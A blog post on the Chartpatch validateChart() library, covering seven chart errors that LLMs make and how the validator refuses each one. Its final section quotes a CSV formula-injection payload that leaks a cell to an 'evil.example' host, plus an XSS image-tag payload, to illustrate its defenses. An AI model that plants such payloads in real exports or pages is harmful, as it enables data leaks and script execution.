---
title: Seven chart crimes LLMs commit (and how to catch them before a pixel renders)
description: From donuts of averages and stacked percentages to unmarked waterfall totals and CSV formula injection—here are 7 real analytical and security failures, the exact validateChart() errors that stop them, and how to repair them.
publishedAt: 2026-12-21
author: Christen Jacquottet
readingTime: 10 min read
tags: Validation, Data Integrity, Security, Chart Crimes
---

# Seven chart crimes LLMs commit (and how to catch them before a pixel renders)

When an LLM generates a bad chart, it almost never crashes React.

Recharts, Chart.js, and D3 will happily render a pie chart of averages, stack percentages up to 210%, silently overwrite duplicate category rows, or add a `Total` row on top of its own sub-bars in a waterfall bridge. There is no red screen of death—just a clean, plausible-looking graphic that lies to whoever is making a decision from it.

Silent analytical lies erode trust faster than a runtime exception. That is why Chartpatch runs every `ChartSpec` through `validateChart(dataset, spec)` in `@chartpatch/core` *before* a single pixel renders—returning structured, machine-readable issues that a model can repair in one turn or that a UI can safely decline.

Below are seven real chart crimes we see in LLM-driven analytics, the exact `validateChart()` issue objects Chartpatch emits in `v0.1.0-preview.2`, and the safe fix for each.

## 1. The donut of averages (`donut-not-additive`)

**The setup:** A user asks *"break down average order value by region."* Your query returns one row per region with `avg_order_value` declared as `{ unit: "currency", currency: "USD", aggregation: "avg" }`. Because the prompt said *"break down,"* the model reaches for a donut chart.

**The bad LLM proposal:**

```json
{
  "schemaVersion": "1",
  "id": "aov-by-region",
  "datasetId": "regional-aov",
  "title": "Average order value by region",
  "type": "donut",
  "category": "region",
  "value": "avg_order_value"
}
```

A donut encodes part-to-whole shares of a sum. Summing three regional averages (`$84 + $92 + $78 = $254`) produces a meaningless denominator, and each slice percentage is fiction.

**Exact `validateChart()` refusal:**

```json
{
  "code": "donut-not-additive",
  "message": "Field \"avg_order_value\" is not additive, so it cannot be shown as parts of a whole.",
  "path": ["value"],
  "fieldId": "avg_order_value"
}
```

**The safe repair:** Change `type` to `"bar"` (`orientation: "vertical"`, `stacking: "none"`) with `measures: ["avg_order_value"]` so each regional average compares cleanly against a zero baseline.

## 2. Stacking percentages (`stack-not-additive`)

**The setup:** Sales win rate (`unit: "percent"`, `percentScale: "whole"`, `aggregation: "avg"`) broken down by `region` and `channel` (`Online`, `Retail`). The model proposes a stacked bar chart so both channels fit in one column per region.

**The bad LLM proposal:**

```json
{
  "schemaVersion": "1",
  "id": "win-rate-stacked",
  "datasetId": "regional-win-rate",
  "title": "Win rate by region and channel",
  "type": "bar",
  "category": "region",
  "measures": ["win_rate"],
  "series": "channel",
  "orientation": "vertical",
  "stacking": "normal"
}
```

Stacking `42%` Online win rate on top of `38%` Retail win rate draws a bar at `80%`—visually implying an 80% combined win rate when the real weighted average sits somewhere near 40%.

**Exact `validateChart()` refusal:**

```json
{
  "code": "stack-not-additive",
  "message": "Percentages, averages, minimums, and maximums are not additive and cannot be stacked."
}
```

Two sibling stacking checks run alongside it: `stack-mixed-units` refuses stacking measures with different units, and `stack-negative` refuses stacking negative values in v0.1.

**The safe repair:** Set `stacking: "none"` to compare channels side by side as grouped bars (`npx shadcn@4.23.0 add https://chartpatch.dev/r/bar-grouped.json`).

## 3. Silent duplicate-key summing (`duplicate-keys`)

**The setup:** A SQL query returns two rows for `"East"` (for example, forgetting `GROUP BY region` or including a second dimension `channel` that the model omits from its chart spec):

```json
[
  { "region": "East", "channel": "Online", "revenue": 612000 },
  { "region": "East", "channel": "Retail", "revenue": 498000 }
]
```

Many charting libraries silently pick the last `"East"` row, draw overlapping bars, or sum rows client-side without telling you whether the metric is even summable.

**The bad LLM proposal:**

```json
{
  "schemaVersion": "1",
  "id": "revenue-by-region",
  "datasetId": "revenue-by-region-channel",
  "title": "Revenue by region",
  "type": "bar",
  "category": "region",
  "measures": ["revenue"],
  "orientation": "vertical",
  "stacking": "none"
}
```

**Exact `validateChart()` refusal:**

```json
{
  "code": "duplicate-keys",
  "message": "More than one row has the same region. Chartpatch does not sum them silently; aggregate upstream or use the table."
}
```

**The safe repair:** Either bind the missing `series: "channel"` dimension so every `(region, channel)` key is unique, re-query with `GROUP BY region` on the server, or fall back to a `table` spec that renders every row verbatim.

## 4. Omitted waterfall step roles and mismatched totals (`waterfall-role-required` and `waterfall-total-mismatch`)

**The setup:** An ARR variance bridge includes `Starting ARR` (`1,000,000`), `New logos` (`+280,000`), `Expansion` (`+140,000`), `Churn` (`-90,000`), and `Total` (`1,330,000`), along with a `step_role` column (`"start"`, `"delta"`, `"total"`).

If the model forgets `roleField`, a naive renderer treats `Total` as another delta bar and leaps from `$1.33M` up to `$2.66M`—double-counting the entire business.

**The bad LLM proposal (missing `roleField`):**

```json
{
  "schemaVersion": "1",
  "id": "arr-bridge",
  "datasetId": "arr-bridge-q4",
  "title": "Q4 ARR bridge",
  "type": "waterfall",
  "category": "step",
  "value": "amount"
}
```

**Exact `validateChart()` refusal:**

```json
{
  "code": "waterfall-role-required",
  "message": "This dataset includes a step-role field (\"step_role\"); specify `roleField` so opening, subtotal, and total rows are never double-counted.",
  "path": ["roleField"],
  "fieldId": "step_role"
}
```

Even if the dataset has no `step_role` column at all, rows labeled `"Total"` or `"Subtotal"` still trip `waterfall-unmarked-total`. And if `roleField` *is* set, Chartpatch reconciles every `"subtotal"` and `"total"` row against the running sum of preceding steps. If an upstream bug reports `Total = 1,400,000` instead of `1,330,000`, the validator refuses it too:

```json
{
  "code": "waterfall-total-mismatch",
  "message": "A total step does not match the running sum of preceding steps. Check upstream aggregation or step roles.",
  "path": ["value"],
  "fieldId": "amount"
}
```

**The safe repair:** Bind `roleField: "step_role"` on reconciled bridge data (`npx shadcn@4.23.0 add https://chartpatch.dev/r/waterfall-variance.json`).

## 5. Mixed percentage scales or units on one shared axis (`combo-dual-axis-required` and `stack-mixed-units`)

**The setup:** Two metrics live in the same dataset—for example `conversion_rate` stored as a fraction (`unit: "percent"`, `percentScale: "fraction"`, e.g. `0.42`) alongside `margin_pct` stored as whole points (`unit: "percent"`, `percentScale: "whole"`, e.g. `42`), or USD `revenue` alongside `%` `margin_pct`.

Because `unitSignature()` in `@chartpatch/core` encodes `unit:currency:percentScale`, `"percent::fraction"` and `"percent::whole"` are never treated as the same unit. Plotting them on one shared y-axis squashes `0.42` flat along the floor next to `42`.

**The bad LLM proposal (combo chart without `dualAxis: true`):**

```json
{
  "schemaVersion": "1",
  "id": "conversion-vs-margin",
  "datasetId": "monthly-kpis",
  "title": "Conversion rate and gross margin",
  "type": "combo",
  "category": "month",
  "barMeasures": ["conversion_rate"],
  "lineMeasures": ["margin_pct"]
}
```

**Exact `validateChart()` refusal:**

```json
{
  "code": "combo-dual-axis-required",
  "message": "Bar and line measures use different percentage scales and cannot share one axis. Set dualAxis: true with barAxisLabel and lineAxisLabel, or normalize their percentScale upstream.",
  "path": ["dualAxis"]
}
```

Two follow-up checks keep the repair honest:

- Setting `dualAxis: true` *without* both `barAxisLabel` and `lineAxisLabel` fails with `combo-dual-axis-unlabeled` so readers never guess which series belongs to which axis.
- Trying to stack two measures with mismatched `unitSignature` values (including `fraction` vs `whole` percentages or `USD` vs `EUR`) fails with `stack-mixed-units`.

**The safe repair:** Normalize percentage scales upstream so two percentages share one axis cleanly, or set `dualAxis: true` with explicit `barAxisLabel` and `lineAxisLabel` when pairing genuinely distinct units like USD revenue bars and `%` margin lines.

## 6. The partial-dataset donut (`donut-incomplete`)

**The setup:** A query runs with `ORDER BY revenue DESC LIMIT 3` across 12 channels. The dataset's completeness metadata honestly records `{ status: "partial", returnedRows: 3, totalRows: 12, reason: "limit" }`.

The model proposes a donut chart anyway. Every slice percentage is computed out of only the top 3 channels—making a 20% channel look like 43% of the company.

**The bad LLM proposal:**

```json
{
  "schemaVersion": "1",
  "id": "top-channels-donut",
  "datasetId": "top-3-channels",
  "title": "Revenue share by channel",
  "type": "donut",
  "category": "channel",
  "value": "revenue"
}
```

**Exact `validateChart()` refusal:**

```json
{
  "code": "donut-incomplete",
  "message": "A donut needs a complete result; this result is partial or of unknown completeness. Use bars or the table."
}
```

**The safe repair:** Switch to horizontal bars (`orientation: "horizontal"`, `stacking: "none"`) so the top 3 channels compare truthfully while `ChartCard` keeps the partial-completeness notice visible.

## 7. Untrusted labels: tooltip HTML/SVG injection and CSV formula injection

Not every chart crime is statistical. Real databases contain user-submitted names, ticket subjects, and campaign labels—and prompt-injected models can propose malicious spec titles:

- Category value: `=HYPERLINK("https://evil.example?leak="&A1,"Review invoice")`
- Spec title or label: `<img src=x onerror=alert(1)>`

A dashboard that interpolates tooltip strings into HTML or writes raw cells into CSV downloads turns a routine chart into an XSS or spreadsheet-execution vector.

Chartpatch defends this surface in three layers:

1. **Schema-level text rejection (`SafeTitleSchema` / `SafeTextSchema`).** In `@chartpatch/core`, spec titles, descriptions, and dual-axis labels reject HTML-like markup (`<...`) and URL schemes (`http://`, `https://`, `javascript:`, `data:`, `vbscript:`) at validation time.
2. **Strict escaping in React and MCP Apps views.** Every React chart block renders category labels and titles as escaped text nodes—never `dangerouslySetInnerHTML`. Standalone MCP Apps views in `@chartpatch/mcp` run under a strict CSP (`default-src 'none'; style-src 'unsafe-inline'; script-src 'unsafe-inline'`), escape all inline SVG and table text through `escapeHtml`, and mount host-fetched view HTML through a strict `DOMParser` allowlist of safe HTML/SVG tags and attributes (dropping `on*` handlers and arbitrary `style` attributes) with zero `eval` or `innerHTML`.
3. **Spreadsheet-safe CSV exports (`@chartpatch/bi-kit`, workspace-private preview in `0.1.0-preview.2`).** `exportDatasetCsv` enables `formulaSafe: true` by default via `neutralizeCsvFormula`, prefixing any non-numeric cell beginning with `=`, `+`, `-`, `@`, `\t`, or `\r` (even after leading ASCII whitespace) with a single quote (`'`):

```ts
import { exportDatasetCsv, exportDatasetJson, neutralizeCsvFormula } from "@chartpatch/bi-kit";

neutralizeCsvFormula('=HYPERLINK("https://evil.example","Click")');
// => "'=HYPERLINK(\"https://evil.example\",\"Click\")"

const safeCsv = exportDatasetCsv(dataset); // formulaSafe: true by default
const exactJson = exportDatasetJson(dataset); // unmutated exact values for pipelines
```

## How repair works—and the honest caveat

When `buildChartToolResult` in `@chartpatch/agent` runs `validateChart` and gets issues back, it returns `status: "error"`, `error.code: "CHART_INVALID"`, and the allowlisted `issues` array without leaking a single row. Most models fix `donut-not-additive`, `stack-not-additive`, `waterfall-role-required`, or `combo-dual-axis-unlabeled` on the very next tool call. If a fixed retry budget (say, one retry) is exhausted, your server re-authorizes the `datasetId` and renders an exact-value `DataTable` fallback instead of guessing.

**The honest caveat:** semantic chart validation catches *mathematical, structural, and security lies*—it cannot catch *business-intent errors*. If a user asks for *"net profit"* and your SQL query selects `gross_revenue`, `validateChart()` sees a valid additive USD column and will happily draw a bar chart of gross revenue. Treat chart validation as a hard floor under every visualization, paired with governed queries or a semantic layer above it.

## Test the validator yourself

- Trigger live `validateChart()` refusals and apply safe repairs interactively in the [Analytics Workbench](/examples/workbench) Chart Crimes sandbox.
- Paste your own browser-only CSV or JSON data and inspect validation issues live in [Studio](/playground).
- Read the full rule table in [Data contracts](/docs/data-contracts), or see how to normalize Postgres, Drizzle, Cube, and Metabase metadata cleanly in [From Postgres, Drizzle, Cube, or Metabase to validated AI charts in 3 lines](/blog/postgres-drizzle-cube-metabase-to-ai-charts-in-3-lines).
